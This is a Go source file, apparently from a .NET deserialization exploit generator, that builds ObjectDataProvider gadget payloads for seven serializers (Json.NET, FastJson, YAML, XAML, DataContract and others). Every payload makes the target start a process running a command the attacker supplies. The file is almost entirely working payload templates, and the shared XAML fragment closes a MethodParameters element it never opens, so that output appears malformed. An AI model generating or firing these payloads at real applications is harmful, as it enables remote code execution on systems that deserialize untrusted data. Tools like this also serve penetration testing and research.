package gadget

import (
	"fmt"
	"strings"

	"g0serial/internal/escape"
	"g0serial/internal/model"
	"g0serial/internal/spec"
)

func init() { Register(&ObjectDataProvider{}) }

const (
	odpType                = "System.Windows.Data.ObjectDataProvider, PresentationFramework, Version=4.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35"
	arrayListType          = "System.Collections.ArrayList, mscorlib, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089"
	processType            = "System.Diagnostics.Process, System, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089"
	psiType                = "System.Diagnostics.ProcessStartInfo, System, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089"
	xamlReaderType         = "System.Windows.Markup.XamlReader, PresentationFramework, Version=4.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35"
	losFormatterType       = "System.Web.UI.LosFormatter, System.Web, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b03f5f7f11d50a3a"
	expandedWrapperXaml    = "System.Data.Services.Internal.ExpandedWrapper`2[[System.Windows.Markup.XamlReader, PresentationFramework, Version=4.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35],[System.Windows.Data.ObjectDataProvider, PresentationFramework, Version=4.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35]], System.Data.Services, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089"
	expandedWrapperProcess = "System.Data.Services.Internal.ExpandedWrapper`2[[System.Diagnostics.Process, System, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089],[System.Windows.Data.ObjectDataProvider, PresentationFramework, Version=4.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35]],System.Data.Services, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089"
)

// process.start
type ObjectDataProvider struct{}

func (*ObjectDataProvider) Name() string { return "ObjectDataProvider" }

func (*ObjectDataProvider) SupportedFormatters() []string {
	return []string{
		spec.FormatterJsonNet,
		spec.FormatterFastJson,
		spec.FormatterJavaScriptSerializer,
		spec.FormatterXmlSerializer,
		spec.FormatterDataContract,
		spec.FormatterYamlDotNet,
		spec.FormatterXaml,
	}
}

func (g *ObjectDataProvider) Build(formatter string, cmd spec.Command, opts spec.Options) (model.Node, error) {
	switch formatter {
	case spec.FormatterJsonNet:
		return g.buildJSONNet(cmd), nil
	case spec.FormatterFastJson:
		return g.buildFastJson(cmd, opts), nil
	case spec.FormatterJavaScriptSerializer:
		return g.buildJavaScriptSerializer(cmd, opts), nil
	case spec.FormatterYamlDotNet:
		return g.buildYaml(cmd, opts), nil
	case spec.FormatterXmlSerializer:
		return g.buildXmlSerializer(cmd, opts), nil
	case spec.FormatterDataContract:
		return g.buildDataContract(cmd, opts), nil
	case spec.FormatterXaml:
		return g.buildXaml(cmd, opts), nil
	default:
		return nil, fmt.Errorf("ObjectDataProvider does not support formatter %q", formatter)
	}
}

func (g *ObjectDataProvider) buildJSONNet(cmd spec.Command) model.Node {
	params := []model.Node{model.String(cmd.FileName)}
	if cmd.HasArgs {
		params = append(params, model.String(cmd.Arguments))
	}
	return &model.Object{
		Type: model.ParseTypeRef(odpType),
		Fields: []model.Field{
			{Name: "MethodName", Value: model.String("Start")},
			{Name: "MethodParameters", Value: &model.Array{Type: model.ParseTypeRef(arrayListType), Values: params}},
			{Name: "ObjectInstance", Value: &model.Object{Type: model.ParseTypeRef(processType)}},
		},
	}
}

func (g *ObjectDataProvider) buildFastJson(cmd spec.Command, opts spec.Options) model.Node {
	cmdPart := `"FileName":"` + escape.JSONSingleQuoted(cmd.FileName) + `"`
	if cmd.HasArgs {
		cmdPart += `,"Arguments":"` + escape.JSONSingleQuoted(cmd.Arguments) + `"`
	}
	t := `{
  "$types":{
    "System.Windows.Data.ObjectDataProvider, PresentationFramework, Version = 4.0.0.0, Culture = neutral, PublicKeyToken = 31bf3856ad364e35":"1",
    "System.Diagnostics.Process, System, Version = 4.0.0.0, Culture = neutral, PublicKeyToken = b77a5c561934e089":"2",
    "System.Diagnostics.ProcessStartInfo, System, Version = 4.0.0.0, Culture = neutral, PublicKeyToken = b77a5c561934e089":"3"
  },
  "$type":"1",
  "ObjectInstance":{
    "$type":"2",
    "StartInfo":{
      "$type":"3",
      ` + cmdPart + `
    }
  },
  "MethodName":"Start"
}`
	return renderRaw(t, opts, false)
}

func (g *ObjectDataProvider) buildJavaScriptSerializer(cmd spec.Command, opts spec.Options) model.Node {
	cmdPart := `'FileName':'` + escape.JSONSingleQuoted(cmd.FileName) + `'`
	if cmd.HasArgs {
		cmdPart += `, 'Arguments':'` + escape.JSONSingleQuoted(cmd.Arguments) + `'`
	}
	t := `{
    '__type':'SYSTEM_OBJECTDATAPROVIDER', 
    'MethodName':'Start',
    'ObjectInstance':{
        '__type':'SYSTEM_PROCESS',
        'StartInfo': {
            '__type':'SYSTEM_PSI',
            ` + cmdPart + `
        }
    }
}`
	t = replaceAll(t,
		"SYSTEM_OBJECTDATAPROVIDER", odpType,
		"SYSTEM_PROCESS", processType,
		"SYSTEM_PSI", psiType)
	return renderRaw(t, opts, false)
}

func (g *ObjectDataProvider) buildYaml(cmd spec.Command, opts spec.Options) model.Node {
	cmdPart := "FileName: " + escape.JSONSingleQuoted(cmd.FileName)
	if cmd.HasArgs {
		cmdPart += "\n\t\t\t\t\tArguments: " + escape.JSONSingleQuoted(cmd.Arguments)
	}
	t := `
!<!System.Windows.Data.ObjectDataProvider,PresentationFramework,Version=4.0.0.0,Culture=neutral,PublicKeyToken=31bf3856ad364e35> {
    MethodName: Start,
	ObjectInstance: 
		!<!System.Diagnostics.Process,System,Version=4.0.0.0,Culture=neutral,PublicKeyToken=b77a5c561934e089> {
			StartInfo:
				!<!System.Diagnostics.ProcessStartInfo,System,Version=4.0.0.0,Culture=neutral,PublicKeyToken=b77a5c561934e089> {
					` + cmdPart + `

                }
        }
}`
	return renderRaw(t, opts, false)
}

// xaml compartido
func xamlFragment(cmd spec.Command) string {
	cmdPart := fmt.Sprintf("<b:String>%s</b:String>", escape.XMLText(cmd.FileName))
	if cmd.HasArgs {
		cmdPart += fmt.Sprintf("<b:String>%s</b:String>", escape.XMLText(cmd.Arguments))
	}
	return `<ResourceDictionary xmlns="http://schemas.microsoft.com/winfx/2006/xaml/presentation" xmlns:d="http://schemas.microsoft.com/winfx/2006/xaml" xmlns:b="clr-namespace:System;assembly=mscorlib" xmlns:c="clr-namespace:System.Diagnostics;assembly=system"><ObjectDataProvider d:Key="" ObjectType="{d:Type c:Process}" MethodName="Start">` + cmdPart + `</ObjectDataProvider.MethodParameters></ObjectDataProvider></ResourceDictionary>`
}

func (g *ObjectDataProvider) buildXaml(cmd spec.Command, opts spec.Options) model.Node {
	cmdPart := fmt.Sprintf("<sys:String>%s</sys:String>", escape.XMLText(cmd.FileName))
	if cmd.HasArgs {
		cmdPart += fmt.Sprintf("\n      <sys:String>%s</sys:String>", escape.XMLText(cmd.Arguments))
	}
	t := `<ResourceDictionary xmlns="http://schemas.microsoft.com/winfx/2006/xaml/presentation" xmlns:x="http://schemas.microsoft.com/winfx/2006/xaml" xmlns:sys="clr-namespace:System;assembly=mscorlib" xmlns:diag="clr-namespace:System.Diagnostics;assembly=system">
  <ObjectDataProvider x:Key="" ObjectType="{x:Type diag:Process}" MethodName="Start">
    <ObjectDataProvider.MethodParameters>
      ` + cmdPart + `
    </ObjectDataProvider.MethodParameters>
  </ObjectDataProvider>
</ResourceDictionary>`
	return renderRaw(t, opts, true)
}

func (g *ObjectDataProvider) buildXmlSerializer(cmd spec.Command, opts spec.Options) model.Node {
	fragment := escape.XMLText(xamlFragment(cmd))
	t := `<?xml version="1.0"?>
<root type="` + expandedWrapperXaml + `">
    <ExpandedWrapperOfXamlReaderObjectDataProvider xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema" >
        <ExpandedElement/>
        <ProjectedProperty0>
            <MethodName>Parse</MethodName>
            <MethodParameters>
                <anyType xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema" xsi:type="xsd:string">
                    <![CDATA[` + fragment + `]]>
                </anyType>
            </MethodParameters>
            <ObjectInstance xsi:type="XamlReader"></ObjectInstance>
        </ProjectedProperty0>
    </ExpandedWrapperOfXamlReaderObjectDataProvider>
</root>
`
	return renderRaw(t, opts, true)
}

func (g *ObjectDataProvider) buildDataContract(cmd spec.Command, opts spec.Options) model.Node {
	t := `<?xml version="1.0"?>
<root type="` + expandedWrapperProcess + `">
    <ExpandedWrapperOfProcessObjectDataProviderpaO_SOqJL xmlns="http://schemas.datacontract.org/2004/07/System.Data.Services.Internal" 
                                                         xmlns:c="http://www.w3.org/2001/XMLSchema"
                                                         xmlns:i="http://www.w3.org/2001/XMLSchema-instance"
                                                         xmlns:z="http://schemas.microsoft.com/2003/10/Serialization/"
                                                         >
      <ExpandedElement z:Id="ref1" >
        <__identity i:nil="true" xmlns="http://schemas.datacontract.org/2004/07/System"/>
      </ExpandedElement>
      <ProjectedProperty0 xmlns:a="http://schemas.datacontract.org/2004/07/System.Windows.Data">
        <a:MethodName>Start</a:MethodName>
        <a:MethodParameters xmlns:b="http://schemas.microsoft.com/2003/10/Serialization/Arrays">
          <anyType i:type="c:string" xmlns="http://schemas.microsoft.com/2003/10/Serialization/Arrays">` + escape.XMLText(cmd.FileName) + `</anyType>
        </a:MethodParameters>
        <a:ObjectInstance z:Ref="ref1"/>
      </ProjectedProperty0>
    </ExpandedWrapperOfProcessObjectDataProviderpaO_SOqJL>
</root>
`
	return renderRaw(t, opts, true)
}

func renderRaw(t string, opts spec.Options, xml bool) model.Node {
	if opts.Minify {
		if xml {
			t = escape.MinifyXML(t)
		} else {
			t = escape.MinifyJSON(t)
		}
	}
	return model.Raw(t)
}

func replaceAll(s string, pairs ...string) string {
	for i := 0; i+1 < len(pairs); i += 2 {
		s = strings.ReplaceAll(s, pairs[i], pairs[i+1])
	}
	return s
}
